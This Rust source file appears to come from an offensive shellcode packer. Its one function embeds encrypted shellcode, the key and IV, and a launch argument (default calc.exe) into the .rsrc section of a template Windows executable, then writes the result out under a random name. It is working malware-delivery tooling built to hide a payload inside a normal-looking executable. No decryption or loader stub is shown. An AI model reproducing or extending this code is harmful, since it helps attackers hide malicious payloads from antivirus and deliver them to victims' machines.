

use anyhow::{Result, Context, bail};
use std::path::PathBuf;
use std::fs;
use rand::{thread_rng, Rng};
use rand::distributions::Alphanumeric;

use crate::utils::{green, blue, red, yellow};
use crate::pe_parser::PEFile;




pub fn build_packed_exe(
	// args 
	encrypted_data: &[u8],
	args: Option<&str>,
	template_pe_path: &PathBuf,
	key: &[u8;32],
	iv: &[u8;12],

	) -> Result<String> {

	println!("{} Building packed executable ...", green("[*]"));

	let mut file_bytes = fs::read(template_pe_path)
		.context("Failed to read template executable!")?;
	
	let original_size = file_bytes.len();
	println!("{} Template loaded: {} bytes", blue("[+]"), original_size);

	let pe = PEFile::from_bytes(&file_bytes)
		.context("Failed to parse the template executable!")?;

	let rsrc_section = pe.sections.iter()
		.find(|s| s.Name.starts_with(b".rsrc"))
		.context(".rsrc section wasn't found!!")?;

	let	section_name   = String::from_utf8_lossy(&rsrc_section.Name);
	let rsrc_offset    = rsrc_section.PointerToRawData as usize;
	let rsrc_size      = rsrc_section.SizeOfRawData as usize; 

	println!("{} Found .rsrc section:", blue("[+]"));
    println!("    Raw offset: 0x{:X}", rsrc_offset);
    println!("    Raw size: {} bytes", rsrc_size);


    let mut payload: Vec<u8> = Vec::new();
    // Structure: [DATA][4-bytes][encrypted shellcode][ARGS][encrypted arguments][KEY_][32 bytes key][IV_][12 bytes iv][END_]
    
    payload.extend(b"DATA");
    payload.extend(&(encrypted_data.len() as u32).to_le_bytes());
    payload.extend(encrypted_data);

    let args_str = args
        .map(|s| s.to_string())  // Convert Option<&str> to Option<String>
        .unwrap_or_else(|| "C:\\Windows\\System32\\calc.exe".to_string()); // Use calc.exe as the default if value is set to None

    payload.extend(b"ARGS");
	payload.extend(&(args_str.len() as u32).to_le_bytes());
	payload.extend(args_str.as_bytes());
    
    payload.extend(b"KEY_");
    payload.extend(key);
    payload.extend(b"IV__");
    payload.extend(iv);
    payload.extend(b"END_");

	let payload_size = payload.len();

    let resource_header_size = 64;
    let data_area_start = rsrc_offset + resource_header_size;
    let data_area_size = rsrc_size - resource_header_size;

    
    if payload_size > data_area_size {
        bail!("Payload too large! Need {} bytes, .rsrc data area has {} bytes", 
              payload_size, data_area_size);
    }


    let write_offset = data_area_start;
    let write_end    = write_offset + payload_size;
    println!("{} Writing payload ({} bytes)", blue("[+]"), payload_size);


    if write_end > file_bytes.len() {
        bail!("Write would exceed file bounds");
	}

    file_bytes[write_offset..write_end].copy_from_slice(&payload);
    

    let packed_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("packed");
    fs::create_dir_all(&packed_dir)
        .context("Failed to create output directory")?;

    // Generate a random name
    let rand_name: String = thread_rng()
        .sample_iter(Alphanumeric)
        .take(10)
        .map(char::from)
        .collect();

    let output_path = packed_dir.join(format!("{}.exe", rand_name));

    // Write the packed file to disk
    fs::write(&output_path, &file_bytes)
        .context("Failed to write packed executable")?;

    println!("{} Packed executable created: {}", green("[*]"), green(output_path.display()));


    Ok(output_path.to_string_lossy().into_owned())


}

